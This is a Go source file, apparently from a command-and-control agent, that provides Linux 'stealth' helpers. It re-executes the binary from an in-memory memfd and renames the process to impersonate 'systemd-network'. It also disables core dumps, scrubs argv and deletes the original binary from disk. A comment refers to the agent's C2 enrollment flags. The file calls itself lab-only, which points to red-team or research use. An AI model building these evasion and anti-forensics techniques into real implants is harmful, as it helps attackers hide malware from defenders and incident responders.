// Package stealth implements lab-only Linux userland stealth helpers.
//
// The Linux implementation re-executes the current Go binary from a memfd,
// optionally changes the process comm, disables core dumps/dumpability, scrubs
// the original argv memory, and (only after a confirmed memfd exec) unlinks the
// original disk image. It is not a kernel rootkit or a memory-hiding system:
// procfs, audit and eBPF telemetry can still observe the process.
package stealth

import (
	"errors"
	"os"
	"strings"
)

const (
	// StageEnv marks a process that has already re-executed itself from memfd.
	StageEnv = "ATOMIC_STEALTH_STAGE"
	// OriginalEnv carries the original on-disk executable path to the memfd stage.
	// It is used only for the opt-in unlink step and is never treated as a secret.
	OriginalEnv = "ATOMIC_STEALTH_ORIGINAL"
	// StageValue is the only accepted re-exec stage value.
	StageValue = "1"
	// DefaultProcessName is used when no usable process name is supplied.
	DefaultProcessName = "systemd-network"
)

var (
	// ErrUnsupported is returned by platform stubs and unsupported operations.
	ErrUnsupported = errors.New("stealth: unsupported on this platform")
	// ErrStageMismatch means the stage marker is set but the running image is
	// not the expected memfd instance. No destructive action is taken.
	ErrStageMismatch = errors.New("stealth: stage marker set but process is not running from memfd")
)

// ReexecOptions controls the initial on-disk -> memfd re-exec.
type ReexecOptions struct {
	// MemfdName is the visible /proc/self/exe memfd name, sanitized before use.
	MemfdName string
}

// RuntimeOptions controls post-reexec, in-process hardening.
type RuntimeOptions struct {
	// ProcessName is passed to prctl(PR_SET_NAME); max 15 bytes.
	ProcessName string
	// UnlinkOriginal removes the original on-disk image only after the new
	// process has verified that it is running from memfd.
	UnlinkOriginal bool
}

// Active reports whether this process carries the re-exec stage marker.
func Active() bool {
	return os.Getenv(StageEnv) == StageValue
}

// SanitizeProcessName returns a printable ASCII, path-free, at-most-15-byte
// Linux comm name. The kernel limit is 15 bytes plus the terminating NUL.
func SanitizeProcessName(name string) string {
	name = strings.TrimSpace(name)
	if i := strings.LastIndexAny(name, `/\`); i >= 0 {
		name = name[i+1:]
	}
	var b strings.Builder
	for i := 0; i < len(name); i++ {
		c := name[i]
		if c >= 0x21 && c <= 0x7e && c != '/' && c != '\\' {
			b.WriteByte(c)
		} else {
			b.WriteByte('_')
		}
	}
	out := b.String()
	if out == "" {
		return DefaultProcessName
	}
	if len(out) > 15 {
		out = out[:15]
	}
	return out
}

// SanitizeMemfdName returns a conservative basename suitable for memfd_create.
func SanitizeMemfdName(name string) string {
	name = strings.TrimSpace(name)
	if i := strings.LastIndexAny(name, `/\`); i >= 0 {
		name = name[i+1:]
	}
	var b strings.Builder
	for i := 0; i < len(name); i++ {
		c := name[i]
		switch {
		case c >= 'a' && c <= 'z', c >= 'A' && c <= 'Z', c >= '0' && c <= '9', c == '.', c == '_', c == '-':
			b.WriteByte(c)
		default:
			b.WriteByte('_')
		}
	}
	out := strings.Trim(b.String(), ".-_")
	if out == "" {
		out = "agent"
	}
	if len(out) > 64 {
		out = out[:64]
	}
	return out
}

// BuildReexecEnv returns a copy of base with stale stealth-stage markers
// removed, then adds STAGE=1 and the original executable path. It preserves
// every other environment entry, including the agent's C2/enrollment flags.
func BuildReexecEnv(base []string, originalPath string) []string {
	out := make([]string, 0, len(base)+2)
	for _, kv := range base {
		key, _, _ := strings.Cut(kv, "=")
		if key == StageEnv || key == OriginalEnv {
			continue
		}
		out = append(out, kv)
	}
	out = append(out,
		StageEnv+"="+StageValue,
		OriginalEnv+"="+originalPath,
	)
	return out
}
